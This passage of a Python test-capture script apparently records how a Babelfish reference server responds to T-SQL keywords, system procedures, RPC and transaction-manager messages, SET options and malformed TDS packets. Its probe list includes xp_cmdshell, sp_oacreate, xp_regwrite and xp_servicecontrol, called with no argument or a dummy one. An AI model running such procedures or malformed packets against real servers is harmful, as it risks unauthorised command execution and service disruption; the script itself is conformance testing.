containstable continue convert create cross current current_catalog current_date current_role
current_schema current_time current_timestamp current_user cursor database dbcc deallocate
declare default deferrable delete deny desc disk distinct distributed do double drop dump
else end errlvl escape except exec execute exists exit external false fetch file fillfactor
for foreign freetext freetexttable freeze from full function go goto grant group having help
holdlock identity identity_insert identitycol if ilike in index initially inner insert
intersect into is isnull join key kill lateral leading left like limit lineno load localtime
localtimestamp merge national natural nocheck nonclustered not notnull null nullif of off
offset offsets on only open opendatasource openquery openrowset openxml option or order outer
over overlaps percent pivot placing plan precision primary print proc procedure public quit
raiserror read readtext reconfigure references replication restore restrict return returning
revert revoke right rollback rowcount rowguidcol rule save schema securityaudit select
semantickeyphrasetable semanticsimilaritydetailstable semanticsimilaritytable session_user
set setuser show shutdown similar some statistics symmetric system_user table tablesample
textsize then to top trailing tran transaction trigger true truncate try_convert tsequal
union unique unpivot update updatetext use user using values variadic varying verbose view
waitfor when where while window with within writetext xml zzz_nothing""".split()


@group
def g_words(run):
    c = open_plain(run, "words", database="northwind")
    count = 0

    def ask(text):
        nonlocal c, count
        if c.closed:
            count += 1
            c = open_plain(run, f"words_{count}", database="northwind")
        sql(c, text, timeout=5)

    for word in WORDS:
        ask(f"SELECT {word}")
        ask(word)
        ask(f"{word} zzz")
    finish(c)


# Procedures that exist, or that the reference knows to refuse: with no argument and with one.
PROCEDURES = """sp_addlinkedserver sp_addlogin sp_addrole sp_addrolemember sp_addsrvrolemember
sp_adduser sp_columns sp_configure sp_databases sp_datatype_info sp_depends
sp_describe_first_result_set sp_describe_undeclared_parameters sp_droplogin sp_dropuser
sp_execute_external_script sp_executesql sp_getapplock sp_grantdbaccess sp_help sp_helpdb
sp_helplogins sp_helprolemember sp_helptext sp_helpuser sp_linkedservers sp_lock
sp_makewebtask sp_monitor sp_msforeachdb sp_msforeachtable sp_oacreate sp_oamethod
sp_password sp_releaseapplock sp_rename sp_server_info sp_spaceused sp_special_columns
sp_sproc_columns sp_statistics sp_stored_procedures sp_tables sp_unprepare sp_who sp_who2
xp_cmdshell xp_dirtree xp_fileexist xp_instance_regread xp_loginconfig xp_logininfo xp_msver
xp_qv xp_regread sp_add_job sp_add_jobstep sp_addextendedproc sp_dropextendedproc sp_enum_oledb_providers
sp_helpindex sp_helpconstraint sp_oagetproperty sp_oadestroy sp_readerrorlog sp_start_job
sp_prepare sp_prepexec sp_execute sp_cursoropen sp_reset_connection sp_addumpdevice
xp_availablemedia xp_enumdsn xp_enumerrorlogs xp_readerrorlog xp_regwrite xp_regenumvalues
xp_servicecontrol xp_subdirs""".split()


@group
def g_procedures(run):
    for database in ("master", "northwind"):
        c = open_plain(run, f"procedures_{database}", database=database)
        count = 0
        for name in PROCEDURES:
            for text in (f"EXEC {name}", f"EXEC {name} 'a'"):
                if c.closed:
                    count += 1
                    c = open_plain(run, f"procedures_{database}_{count}", database=database)
                # The first sp_who of a fresh server takes many seconds.
                sql(c, text, timeout=45)
        finish(c)


# Catalog views a client reads whole, in two databases.
VIEWS = ["sys.databases", "sys.tables", "sys.objects", "sys.columns", "sys.schemas",
         "sys.servers", "sys.configurations", "sys.server_principals", "sys.sql_logins",
         "sys.database_principals", "sys.types", "sys.views", "sys.procedures",
         "sys.sysdatabases", "sys.syslogins", "master..sysdatabases", "master.dbo.sysdatabases",
         "master..syslogins", "sysdatabases", "sysobjects", "sys.sysobjects",
         "INFORMATION_SCHEMA.TABLES", "INFORMATION_SCHEMA.COLUMNS", "databases"]


@group
def g_views(run):
    for database in ("master", "northwind"):
        c = open_plain(run, f"views_{database}", database=database)
        for view in VIEWS:
            sql(c, f"SELECT * FROM {view}", timeout=30)
        finish(c)


# The names the reference has in its catalog schemas: no rule may call one of them missing.
@group
def g_catalog_names(run):
    c = open_plain(run, "catalog_names", database="northwind")
    sql(c, "SELECT nspname, relname FROM pg_catalog.pg_class c, pg_catalog.pg_namespace n "
           "WHERE c.relnamespace = n.oid AND nspname IN ('sys', 'information_schema_tsql') "
           "AND relkind IN ('r', 'v', 'm') ORDER BY 1, 2", label="relations", timeout=30)
    sql(c, "SELECT name FROM sys.all_views", label="all_views", timeout=30)
    # The system procedures there are: no rule may call one of them missing.
    sql(c, "SELECT DISTINCT p.proname FROM pg_catalog.pg_proc p, pg_catalog.pg_namespace n "
           "WHERE p.pronamespace = n.oid AND nspname IN ('sys', 'master_dbo', 'msdb_dbo') "
           "AND (p.proname LIKE 'sp[_]%' OR p.proname LIKE 'xp[_]%') ORDER BY 1",
        label="procedures", timeout=30)
    finish(c)


# Statements about names that were never asked anywhere else, so that only the generic rules
# can answer them. Not compiled into exchanges.
GENERIC_NORTHWIND = [
    "SELECT 2", "SELECT 007", "SELECT -1", "SELECT 2147483647", "SELECT 'a'",
    "SELECT 'Hello World'", "SELECT ''", "SELECT foo", "SELECT Bar_9", "SELECT [Quux]",
    "nope", "Nope 7", "nope zzz9",
    "SELECT * FROM nope2", "SELECT * FROM NoPe2", "SELECT * FROM dbo.nope2", "SELECT * FROM #nope2",
    "EXEC nope3", "EXEC dbo.nope3 'a'", "EXEC nope3 1", "EXEC sys.sp_nope 'a'",
    "EXEC master..nope3 'a'", "EXEC master.dbo.nope3", "EXECUTE nope3 N'a'",
    "SELECT SERVERPROPERTY('NoSuchThing')",
    "SELECT N'abc'", "SELECT N''", "SELECT N'Hello World'", "SELECT - 5", "nope 'a'",
    "nope N'a'", "NOPE_W Zzz", "SELECT * FROM NOPE_TABLE_9", "SELECT * FROM Dbo.Nope9",
    "WAITFOR DELAY '00:00:02'", "WAITFOR TIME '23:59'", "RECONFIGURE WITH OVERRIDE",
    "SET TRANSACTION ISOLATION LEVEL BAZ", "EXEC sys.sp_helptext 'zz'",
    "EXEC master..nope7 N'a'", "EXEC master..nope7 5", "EXEC master.dbo.nope7",
]
GENERIC_MASTER = [
    "SELECT * FROM nope4", "EXEC nope4", "EXEC master..nope4 'a'", "EXEC master.dbo.nope4",
    "SELECT 3", "SELECT baz", "SELECT * FROM dbo.nope4",
    "EXEC master..nope8 N'a'", "EXEC master.dbo.nope8 5",
]
# What no rule should claim anything about (the engine answers with its miss).
UNCLAIMED = [
    "SELECT * FROM sys.nope5", "SELECT * FROM INFORMATION_SCHEMA.NOPE5",
    "SELECT * FROM master..sysnope5", "SELECT * FROM a5.b.c", "SELECT * FROM master.dbo.nope5",
    "EXEC a5.b.c5",
]


@group
def g_generic(run):
    for name, database, texts in (("generic_northwind", "northwind", GENERIC_NORTHWIND),
                                  ("generic_master", "master", GENERIC_MASTER),
                                  ("unclaimed", "northwind", UNCLAIMED)):
        c = open_plain(run, name, database=database)
        for text in texts:
            sql(c, text)
        finish(c)
    c = open_plain(run, "generic_tds71", version=V71)
    for text in ["SELECT SERVERPROPERTY('NoSuchThing')", "SELECT 2", "SELECT foo"]:
        sql(c, text, version=V71)
    finish(c)


# --------------------------------------------------------------------------------------------
def body(proc, params):
    """One call of a multi-call RPC message, without the headers."""
    return rpc(proc, params, version=V71)


@group
def g_rpc_statement(run):
    c = open_plain(run, "rpc_inner", database="northwind")

    def exe(text, label=None, proc=10, param=p_nvarchar):
        c.request(RPC, rpc(proc, [param("", text)]), label=label or f"executesql {text}")

    exe("SELECT 42")
    exe("SELECT 'abc'")
    exe("SELECT foo_rpc")
    exe("SELECT * FROM nope_rpc")
    exe("selec 1")
    exe("EXEC nope_inner")
    exe("SELECT 43", label="executesql ntext", param=p_ntext)
    exe("")
    exe("   ")
    for name in ["sys.sp_executesql", "master..sp_executesql", "dbo.sp_executesql",
                 "master.dbo.sp_executesql", "SP_EXECUTESQL", "Sys.Sp_ExecuteSql"]:
        exe("SELECT 44", label=f"name {name}", proc=name)
    exe("USE master")
    exe("SELECT DB_NAME()")
    exe("USE northwind")
    exe("BEGIN TRAN")
    exe("SELECT @@TRANCOUNT")
    exe("ROLLBACK")
    exe("ROLLBACK", label="executesql rollback without transaction")
    exe("SET NOCOUNT ON")
    exe("SELECT 45")
    exe("SET ANSI_NULLS ON")
    exe("BEGIN TRAN", label="executesql begin nocount")
    exe("COMMIT")
    exe("SET NOCOUNT OFF")
    exe("SET ANSI_NULLS ON", label="executesql set nocount off")
    exe("SET FOO ON")
    c.request(RPC, rpc(10, []), label="executesql nothing")
    exe(None, label="executesql null")
    c.request(RPC, rpc(10, [p_int("", 1)]), label="executesql int")
    finish(c)

    c = open_plain(run, "rpc_handles", database="northwind")

    def prepare(text, label, proc=11):
        params = [p_int("", None, status=1), p_nvarchar("", None), p_nvarchar("", text)]
        if proc == 11:
            params.append(p_int("", 1))
        c.request(RPC, rpc(proc, params), label=label)

    prepare("SELECT (((", "prepare syntax error")
    prepare("SELECT * FROM nope_prep", "prepare missing table")
    prepare("SELECT 51", "prepare 51")
    prepare("SELECT 52", "prepare 52")
    prepare("SELECT * FROM nope_px", "prepexec missing table", 13)
    prepare("SELECT 53", "prepexec 53", 13)
    prepare("", "prepare empty")
    prepare("SET ANSI_NULLS ON", "prepare set")
    prepare("BEGIN TRAN", "prepare begin")
    c.request(RPC, rpc(10, [p_nvarchar("", "SELECT @@TRANCOUNT")]), label="prepare ran nothing")
    for handle in (1, 2, 3, 4, 5, 6, 99):
        c.request(RPC, rpc(12, [p_int("", handle)]), label=f"execute {handle}")
    c.request(RPC, rpc(15, [p_int("", 99)]), label="unprepare unknown")
    for proc in (11, 12, 13, 15):
        c.request(RPC, rpc(proc, []), label=f"procedure {proc} with nothing")
    c.request(RPC, rpc(11, [p_int("", None, status=1)]), label="prepare handle only")
    finish(c)

    c = open_plain(run, "rpc_unknown_procedures", database="northwind")
    for name in ["nope_rpc", "dbo.nope_rpc", "sys.nope_rpc", "NoPe_RpC"]:
        c.request(RPC, rpc(name, []), label=name)
    finish(c)

    c = open_plain(run, "rpc_several", database="northwind")
    head = all_headers()
    good = body(10, [p_nvarchar("", "SELECT 61")])
    bad = body(10, [p_nvarchar("", "SELECT * FROM nope_multi")])
    gone = body("nope_multi_proc", [])
    for label, calls in [("two good", [good, good]), ("bad then good", [bad, good]),
                         ("good then bad", [good, bad]), ("three", [gone, good, gone])]:
        c.request(RPC, head + b"\xff".join(calls), label=label)
    finish(c)

    c = open_plain(run, "rpc_types", database="northwind")

    def raw_param(name, kind, data=b""):
        return bytes([len(name)]) + ucs2(name) + bytes([0, kind]) + data

    statement = p_nvarchar("", "SELECT 1")
    for label, proc, params in [
        ("type aa second", 10, [statement, raw_param("@x", 0xAA, b"\x04\x01\x00\x00\x00")]),
        ("type aa first", "sp_nope", [raw_param("", 0xAA, b"\x00\x00")]),
        ("type be", "sp_nope", [raw_param("@abc", 0xBE, b"\x00\x00\x00\x00")]),
        ("type ff nothing after", "sp_nope", [raw_param("@y", 0x0C)]),
    ]:
        c.request(RPC, rpc(proc, params), label=label)
    finish(c)


# --------------------------------------------------------------------------------------------
@group
def g_folding(run):
    for name, kw in [("upper_sa", {"user": "SA"}), ("mixed_admin", {"user": "AdMin"}),
                     ("windows_form", {"user": "NWT\\sa"}), ("accented", {"user": "\u00c4bE"}),
                     ("upper_bad_password", {"user": "BABELFISH_USER", "password": "wrong"}),
                     ("upper_empty_password", {"user": "Sa", "password": ""}),
                     ("mixed_unknown_database", {"database": "NoSuchDB"}),
                     ("upper_user_unknown_database", {"user": "BABELFISH_USER", "database": "NoSuchDB"})]:
        c = open_plain(run, name, **kw)
        finish(c, 2.0)
    c = open_plain(run, "upper_session", user="BABELFISH_USER", database="NorthWind")
    for text in ["SELECT SUSER_NAME()", "SELECT SUSER_SNAME()", "SELECT SYSTEM_USER",
                 "SELECT ORIGINAL_LOGIN()", "USE NoSuchDB", "USE [MiXed Db]", "USE MASTER",
                 "use NorthWind", "SELECT DB_NAME()"]:
        sql(c, text)
    finish(c)


# --------------------------------------------------------------------------------------------
def name_of(text):
    """A save point name in a transaction manager request: its length in bytes, then it."""
    raw = ucs2(text)
    return bytes([len(raw)]) + raw


@group
def g_tm(run):
    def conv(name, steps):
        c = open_plain(run, name, database="northwind")
        for label, step in steps:
            if c.closed:
                break
            if isinstance(step, str):
                sql(c, step, label=label, timeout=5)
            else:
                c.request(TM, tm_request(*step), label=label, timeout=5)
        finish(c)

    count = ("trancount", "SELECT @@TRANCOUNT")
    conv("tm_types", [(f"tm type {k}", (k, b"")) for k in (0, 1, 6, 2, 3, 4, 10, 100)])
    conv("tm_save", [("save without transaction", (9, name_of("a"))), count,
                     ("save nothing", (9, b"\x00")), ("save no payload", (9, b"")),
                     ("begin", (5, b"\x00\x00")), ("save a", (9, name_of("a"))),
                     ("save b", (9, name_of("b"))), ("rollback to a", (8, name_of("a") + b"\x00")),
                     count, ("rollback to A", (8, name_of("A") + b"\x00")),
                     ("rollback to zz", (8, name_of("zz") + b"\x00")), count,
                     ("commit", (7, b"\x00\x00")), count])
    conv("tm_odd_names", [("begin", (5, b"\x00\x00")), ("save odd", (9, b"\x01" + ucs2("a"))),
                          ("rollback odd", (8, b"\x01" + ucs2("a") + b"\x00")), count])
    conv("tm_after_odd_name", [("begin", (5, b"\x00\x00")), ("save odd", (9, b"\x01" + ucs2("a"))),
                               ("commit", (7, b"\x00\x00"))])
    conv("tm_without", [("commit", (7, b"\x00\x00")), count, ("rollback", (8, b"\x00\x00")), count])
    conv("tm_begin_new", [("begin", (5, b"\x00\x00")), ("commit and begin", (7, b"\x00\x01\x00\x00")),
                          count, ("commit and begin iso2", (7, b"\x00\x01\x02\x00")), count,
                          ("rollback and begin", (8, b"\x00\x01\x00\x00")), count,
                          ("commit", (7, b"\x00\x00")), ("commit and begin without", (7, b"\x00\x01\x00\x00")),
                          count])
    conv("tm_named", [("begin named", (5, b"\x00" + name_of("t1"))),
                      ("commit named", (7, name_of("t1") + b"\x00")), count])
    for level in (1, 2, 3, 4, 5, 6, 9, 255):
        conv(f"tm_iso_{level}", [(f"begin iso {level}", (5, bytes([level, 0]))), count,
                                 ("rollback", (8, b"\x00\x00"))])
    for name, kind, payload in [("begin_empty", 5, b""), ("begin_short", 5, b"\x00"),
                                ("commit_empty", 7, b""), ("rollback_empty", 8, b""),
                                ("commit_short", 7, b"\x00")]:
        steps = [("tm short", (kind, payload)), ("after", "SELECT 1")]
        if kind != 5:
            steps.insert(0, ("begin", (5, b"\x00\x00")))
        conv(f"tm_{name}", steps)


# What an error does to an open transaction.
@group
def g_txn_errors(run):
    statements = [
        "SELECT * FROM nope_tx", "SELECT (((", "nope_tx zzz", "SELECT foo_tx", "SELECT from",
        "SELECT 1/0", "RAISERROR('boom', 16, 1)", "THROW 50001, 'x', 1", "EXEC nope_tx",
        "USE nosuch", "EXEC sp_password 'x'", "WAITFOR DELAY '00:00:00'", "SET FOO ON",
        "SET TRANSACTION ISOLATION LEVEL FOO", "SELECT * FROM a.b.c", "PRINT 'x'",
    ]
    for index, text in enumerate(statements):
        c = open_plain(run, f"txn_{index:02d}", database="northwind")
        sql(c, "BEGIN TRAN")
        sql(c, text)
        sql(c, "SELECT @@TRANCOUNT", label="trancount")
        sql(c, "COMMIT")
        finish(c, 0.2)
    for name, message in [("rpc_table", rpc(10, [p_nvarchar("", "SELECT * FROM nope_tx")])),
                          ("rpc_proc", rpc("nope_tx", []))]:
        c = open_plain(run, f"txn_{name}", database="northwind")
        sql(c, "BEGIN TRAN")
        c.request(RPC, message, label=name)
        sql(c, "SELECT @@TRANCOUNT", label="trancount")
        finish(c, 0.2)


# --------------------------------------------------------------------------------------------
SET_OPTIONS = [
    "ANSI_DEFAULTS ON", "ANSI_NULL_DFLT_OFF OFF", "ANSI_NULL_DFLT_ON ON", "ANSI_NULLS ON",
    "ANSI_PADDING ON", "ANSI_WARNINGS ON", "ARITHABORT ON", "ARITHIGNORE OFF",
    "CONCAT_NULL_YIELDS_NULL ON", "CONTEXT_INFO 0x01", "CURSOR_CLOSE_ON_COMMIT OFF",
    "DATEFIRST 7", "DATEFORMAT mdy", "DEADLOCK_PRIORITY LOW", "FIPS_FLAGGER OFF", "FMTONLY OFF",
    "FORCEPLAN OFF", "IMPLICIT_TRANSACTIONS OFF", "LOCK_TIMEOUT -1", "NOCOUNT ON", "NOEXEC OFF",
    "NO_BROWSETABLE OFF", "NUMERIC_ROUNDABORT OFF", "OFFSETS SELECT ON", "PARSEONLY OFF",
    "QUERY_GOVERNOR_COST_LIMIT 0", "QUOTED_IDENTIFIER ON", "REMOTE_PROC_TRANSACTIONS OFF",
    "ROWCOUNT 0", "SHOWPLAN_ALL OFF", "SHOWPLAN_TEXT OFF", "SHOWPLAN_XML OFF",
    "STATISTICS IO ON", "STATISTICS PROFILE OFF", "STATISTICS TIME OFF", "STATISTICS XML OFF",
    "TEXTSIZE 4096", "XACT_ABORT ON", "BABELFISH_SHOWPLAN_ALL OFF", "BABELFISH_STATISTICS PROFILE OFF",
]


@group
def g_set_more(run):
    c = open_plain(run, "set_all", database="northwind")
    for option in SET_OPTIONS:
        if c.closed:
            c = open_plain(run, "set_all_again", database="northwind")
        sql(c, f"SET {option}", timeout=5)
    finish(c)

    c = open_plain(run, "set_unknown", database="northwind")
    for text in ["SET FOO ON", "set foo_bar off", "SET Frob 1", "SET ANSI_NULLS ON; SET FOO ON",
                 "SET TRANSACTION ISOLATION LEVEL READ UNCOMMITTED",
                 "SET TRANSACTION ISOLATION LEVEL SNAPSHOT",
                 "SET TRANSACTION ISOLATION LEVEL REPEATABLE READ",
                 "SET TRANSACTION ISOLATION LEVEL SERIALIZABLE",
                 "SET TRANSACTION ISOLATION LEVEL FOO", "set transaction isolation level bar"]:
        sql(c, text)
    finish(c)

    c = open_plain(run, "set_language", database="northwind")
    for text in ["SET LANGUAGE us_english", "SET LANGUAGE French", "SET LANGUAGE German",
                 "SET LANGUAGE Klingon", "SET LANGUAGE [Fran\u00e7ais]", 'SET LANGUAGE "us_english"',
                 "SET LANGUAGE us_english; SET NOCOUNT ON", "SET NOCOUNT OFF; SET LANGUAGE French",
                 "SET LANGUAGE French SET NOCOUNT OFF"]:
        sql(c, text)
    finish(c)

    c = open_plain(run, "nocount", database="northwind")
    for text in ["SET NOCOUNT ON", "SELECT 1", "SELECT name FROM sys.databases", "SELECT 1/0",
                 "SELECT * FROM nope_nocount", "BEGIN TRAN", "COMMIT"]:
        sql(c, text)
    c.request(RPC, rpc(10, [p_nvarchar("", "SELECT 1")]), label="rpc nocount")
    sql(c, "SET NOCOUNT OFF")
    sql(c, "SELECT 1")
    finish(c)


# --------------------------------------------------------------------------------------------
@group
def g_protocol(run):
    def after(c, label="after", text="SELECT 2 AS z"):
        if not c.closed:
            sql(c, text, label=label, timeout=4)

    cases = [
        ("attention_mid_batch", packet(BATCH, batch("SELECT 1 AS n"), status=0) + packet(ATTENTION, b"")),
        ("attention_mid_rpc", packet(RPC, rpc(10, [p_nvarchar("", "SELECT 1")]), status=0) + packet(ATTENTION, b"")),
        ("attention_mid_payload", packet(BATCH, batch("SELECT 1 "), status=0) + packet(ATTENTION, ucs2("ab"))),
        ("type_change_mid_batch", packet(BATCH, batch("SELECT 1 AS n"), status=0) + packet(RPC, b"")),
    ]
    for name, data in cases:
        c = open_plain(run, name, database="northwind")
        c.send_raw(data, label="probe")
        c.read_message(timeout=4, label="answer")
        c.drain(1.0)
        after(c)
        finish(c)
    for name, status, tran in [("skiptran", 0x10, False), ("skiptran_in_tran", 0x10, True),
                               ("reset_and_skiptran", 0x18, False), ("reset_and_skiptran_in_tran", 0x18, True)]:
        c = open_plain(run, name, database="northwind")
        if tran:
            sql(c, "BEGIN TRAN")
        c.send(BATCH, batch("SELECT 1 AS n"), label="flagged", status_extra=status)
        c.read_message(timeout=4, label="answer")
        c.drain(1.0)
        after(c, text="SELECT @@TRANCOUNT")
        after(c, label="again")
        finish(c)
    good = {"user": USER, "password": PASSWORD}
    long_cases = [("user_128", {"user": "u" * 128}), ("user_129", {"user": "u" * 129}),
                  ("password_128", {"password": "p" * 128}), ("password_129", {"password": "p" * 129}),
                  ("database_129", {"database": "d" * 129}), ("app_128", {"app": "a" * 128}),
                  ("app_129", {"app": "a" * 129}), ("host_129", {"host": "h" * 129}),
                  ("server_129", {"server": "s" * 129}), ("library_129", {"library": "l" * 129}),
                  ("language_129", {"language": "e" * 129})]
    for name, kw in long_cases:
        # Built here: "host" is also the name of the server open_plain connects to.
        c = run.conv(name)
        c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin")
        c.request(LOGIN7, login7(**{**good, **kw}), label="login", timeout=6)
        finish(c, 1.0)


# --------------------------------------------------------------------------------------------
def main():
    out = sys.argv[1]
    wanted = sys.argv[2:] or list(GROUPS)
    os.makedirs(out, exist_ok=True)
    meta = {
        "reference": os.environ.get("LAB_REFERENCE", "unknown"),
        "captured": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "client": "lab/refs/babelfish-5.4.0/capture/probe.py",
    }
    for name in wanted:
        run = Run()
        started = time.time()
        try:
            GROUPS[name](run)
        except Exception as err:  # noqa: BLE001 - a group that breaks is reported, not hidden
            print(f"{name}: FAILED {type(err).__name__}: {err}", file=sys.stderr)
            save(os.path.join(out, f"{name}.json"), run.done, dict(meta, failed=str(err)))
            raise
        save(os.path.join(out, f"{name}.json"), run.done, meta)
        print(f"{name}: {len(run.done)} conversations in {time.time() - started:.1f}s", flush=True)


if __name__ == "__main__":
    main()
